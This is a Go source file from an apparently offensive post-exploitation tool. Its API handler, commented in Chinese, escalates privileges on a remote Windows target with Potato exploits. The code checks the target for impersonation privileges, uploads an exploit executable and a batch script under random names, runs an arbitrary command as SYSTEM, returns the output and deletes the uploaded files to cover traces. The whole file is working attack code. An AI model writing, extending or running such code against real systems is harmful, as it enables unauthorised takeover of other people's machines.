package api

import (
	"aspartame/internal/engine/potato"
	"aspartame/internal/engine/privesc"
	"aspartame/internal/model"
	"context"
	"encoding/json"
	"io"
	"log/slog"
	"net/http"
	"strings"
	"time"
)

// handlePotatoExec 处理 POST /api/potato/exec：用 Potato单次执行一条 SYSTEM 命令。
func (s *Server) handlePotatoExec(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		methodNotAllowed(w, http.MethodPost)
		return
	}
	if !s.toolReady(w) {
		return
	}
	var req struct {
		potatoRequest
		Command string `json:"command"`
	}
	if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&req); err != nil {
		writeError(w, http.StatusBadRequest, "bad_json", "请求体不是合法 JSON")
		return
	}
	if strings.TrimSpace(req.Command) == "" {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "命令不能为空"})
		return
	}
	if _, ok := potato.Get(req.Tool); !ok {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "未知工具: " + req.Tool})
		return
	}
	card := s.cardByName(w, r, req.Name)
	if card == nil {
		return
	}
	req.TransferID = transferID(r)
	ctx, cancel := context.WithTimeout(r.Context(), 5*time.Minute)
	defer cancel()
	s.potatoExecOnce(ctx, w, card, req.potatoRequest, req.Command)
}

func (s *Server) potatoExecOnce(ctx context.Context, w http.ResponseWriter, card *model.Card, req potatoRequest, command string) {
	env := potato.Detect(ctx, s.toolRunner(card, 15*time.Second), s.ensureCardOS(ctx, card))
	if !env.Windows {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "目标不是 Windows"})
		return
	}
	if !env.IsSystem && !env.Impersonate && !env.AssignPrimary {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "当前用户没有 SeImpersonatePrivilege / SeAssignPrimaryTokenPrivilege"})
		return
	}
	tool, _ := potato.Get(req.Tool)
	asset, err := potato.EnsureTool(s.opts.DataDir, tool, env.Arch, env.DotNet4, env.Build)
	if err != nil {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": err.Error()})
		return
	}
	data, err := readLocalFile(asset.Path)
	if err != nil {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "读取本地工具失败: " + err.Error()})
		return
	}
	dir, err := s.potatoPrepareDir(ctx, card, potatoDirCandidates(req.Dir, card, env))
	if err != nil {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": err.Error()})
		return
	}
	id := randomHex(6)
	remoteTool := privesc.RemoteJoin(dir, "ea_"+id+".exe")
	batPath := privesc.RemoteJoin(dir, "eb_"+id+".bat")
	toolLog := privesc.RemoteJoin(dir, "el_"+id+".txt")
	whoFile := privesc.RemoteJoin(dir, "ew_"+id+".txt")
	outFile := privesc.RemoteJoin(dir, "eo_"+id+".txt")
	exitFile := privesc.RemoteJoin(dir, "ex_"+id+".txt")
	defer s.potatoDelete(ctx, card, remoteTool, batPath, toolLog, whoFile, outFile, exitFile)

	if res := s.potatoUpload(ctx, card, remoteTool, data, req.TransferID); !res.Success {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "上传工具失败: " + res.Message})
		return
	}
	batch := potato.BuildExecBatch(potato.ExecBatch{
		WhoFile: winPath(whoFile), OutFile: winPath(outFile), ExitFile: winPath(exitFile), Command: command,
		GrantUser: env.User,
	})
	if res := s.potatoUpload(ctx, card, batPath, batch, req.TransferID); !res.Success {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "上传执行脚本失败: " + res.Message})
		return
	}
	cmdPath := strings.TrimRight(env.SystemRoot, `\`) + `\System32\cmd.exe`
	args, err := potato.BuildArgs(tool.ID, potato.Options{
		CmdPath: cmdPath, BatPath: winPath(batPath),
		ListenPort: req.ListenPort, CLSID: req.CLSID, Redirector: req.Redirector,
	})
	if err != nil {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": err.Error()})
		return
	}
	toolOut, runErr := s.potatoRunTool(ctx, card, potato.BuildCommand(winPath(remoteTool), args), toolLog, potatoToolTimeout)
	who, whoOK, _ := s.potatoWaitWhoamiAfterTool(ctx, card, whoFile, toolLog, toolOut)
	var output string
	if whoOK {
		output, _ = s.potatoWaitText(ctx, card, outFile, potatoExecWait)
	} else {
		// 批处理没启动，等输出文件没有意义；重新读工具日志并清理卡住的进程。
		toolOut = s.potatoToolFailureLog(ctx, card, remoteTool, toolLog)
		slog.Warn("potato/exec: 未拿到 SYSTEM", "card", card.Name, "tool", tool.ID,
			"firstTail", tailText(toolOut, 600), "runErr", runErr)
		s.potatoLogFileStates(ctx, card, map[string]string{
			"whoami": whoFile, "output": outFile, "exitCode": exitFile, "toolLog": toolLog,
		})
		effPort := req.ListenPort
		if effPort == 0 {
			effPort = 9999
		}
		s.potatoDiagnose(ctx, card, remoteTool, effPort)
	}
	success := potato.IsSystemUser(who)
	message := "命令已以 SYSTEM 执行"
	if !success {
		message = "提权失败，whoami: " + clipText(strings.TrimSpace(who), 200)
		if !whoOK {
			message = "提权失败：Potato 工具未拿到 SYSTEM（whoami 未生成），已清理残留进程；请重试或更换 CLSID/工具"
		}
	}
	writeJSON(w, http.StatusOK, map[string]any{
		"success": success, "message": message,
		"whoami": strings.TrimSpace(who), "output": strings.TrimSpace(output),
		"toolOutput": strings.TrimSpace(toolOut), "error": runErr,
	})
}
